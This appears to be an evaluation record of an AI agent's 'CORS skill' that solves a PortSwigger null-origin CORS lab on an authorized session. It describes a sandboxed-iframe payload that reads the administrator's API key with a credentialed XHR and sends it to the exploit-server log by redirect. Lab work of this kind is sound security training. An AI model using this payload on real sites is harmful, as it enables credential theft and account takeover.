# CORS skill - Eval

Validated against the hardest **driveable** PortSwigger CORS lab on 2026-11-29 (per instruction:
skip the easy labs, focus on the hard ones). CORS has 3 labs; the two APPRENTICE labs are
basic-origin-reflection (easy, skipped) and trusted-null-origin (the harder of the driveable two,
run below), and the PRACTITIONER lab (trusted-insecure-protocols) is MITM-gated and not driveable
in-agent (documented).
**Result: 1/1 GREEN on the targeted hard driveable lab.**

Method: driven live on the user's authorized PortSwigger session, using the exploit server +
simulated victim (same pattern that solved the CSRF labs). Logged into the lab as the published
fixture user `wiener:peter` via a same-origin `fetch`; confirmed `/accountDetails` returns the API
key; then hosted the null-origin exploit on the exploit server and `DELIVER_TO_VICTIM`. The victim
here is the **administrator**, whose browser ran the exploit, read the admin's credentialed
`/accountDetails` cross-origin, and exfiltrated it to the exploit-server access log. Recovered the
admin API key from the log and submitted it (`/submitSolution` -> `{"correct":true}`).

| Lab (difficulty) | Technique | What solved it | Skill ref | Result |
|------------------|-----------|----------------|-----------|--------|
| CORS vulnerability with trusted null origin (APPRENTICE; the harder driveable lab) | Forge `Origin: null` + credentialed cross-origin read + token theft | The server trusts `ACAO: null` + `ACAC: true`. Delivered a hidden **sandboxed iframe** (`sandbox="allow-scripts allow-top-navigation allow-forms"` + `srcdoc`) whose script does `XHR open('get', LAB/accountDetails); withCredentials=true; send()` then `location = EXPLOIT/log?key=<responseText>`. Sandbox makes the request's Origin `null` (trusted); `withCredentials` sends the victim admin's lab cookie; the admin's account JSON (incl. `apikey`) lands in the exploit-server access log. Read the key from the log, submitted it. | null-and-subdomain-trust §null; exploitation-and-impact | GREEN |

## Key technique notes (surfaced by the eval)
- **Sandboxed-iframe null forge is the whole trick.** `sandbox="allow-scripts"` (no
  `allow-same-origin`) gives the document a `null` origin, so the credentialed XHR it fires carries
  `Origin: null`, which this lab's ACAO whitelists. `allow-top-navigation` is what lets the
  `location=` exfiltrate the stolen key to the exploit server.
- **`withCredentials` sends the TARGET's cookies regardless of the iframe's origin.** The sandbox
  changes the Origin header to null but the browser still attaches the lab's (victim admin's) session
  cookie to the cross-origin request, so the read is in-session - that is the whole point of a
  credentialed CORS misconfig.
- **This is the full ATO-shaped primitive.** The exploit reads another user's (the admin's)
  credentialed data cross-origin and recovers a replayable secret (API key + session token), which is
  exactly the "read -> replay -> account takeover" chain the skill centers on (Kettle's API-key theft,
  Hostinger's token theft). The grader's check is the stolen admin key, so the solve proves the
  cross-origin credentialed read actually happened.
- **Exploit-server + simulated-victim delivery is driveable in-agent** (store via same-origin fetch
  with `formAction=DELIVER_TO_VICTIM`; read the exfil back from the exploit-server access log at
  `/log?key=...`).

## Not run (by instruction / harness)
- **Basic origin reflection (APPRENTICE)** - easy; same read-and-exfil PoC without the null forge.
  Skipped per the hard-labs-only instruction; fully covered by the skill.
- **Trusted insecure protocols (PRACTITIONER)** - requires an active MITM to redirect the victim to
  the trusted `http://` subdomain and inject the CORS-read page. Network interception is not available
  in-agent, so this is a harness limit, not a skill gap; documented in
  `origin-validation-bypasses.md §protocol`.

## Why this class was driveable (vs the harness walls)
The exploit is delivered to a simulated victim via the exploit server and the solve is a stolen
secret read back from a URL the attacker controls (the exploit-server log) - no `document.cookie`
tampering and no out-of-band Collaborator callback. The one non-driveable CORS lab needs a MITM, not
a cookie/OOB channel.

**Bottom line:** 1/1 green on the hardest driveable CORS lab, exercising the null-origin forge +
credentialed cross-origin read + secret-theft chain end to end in-agent (no skill gap).
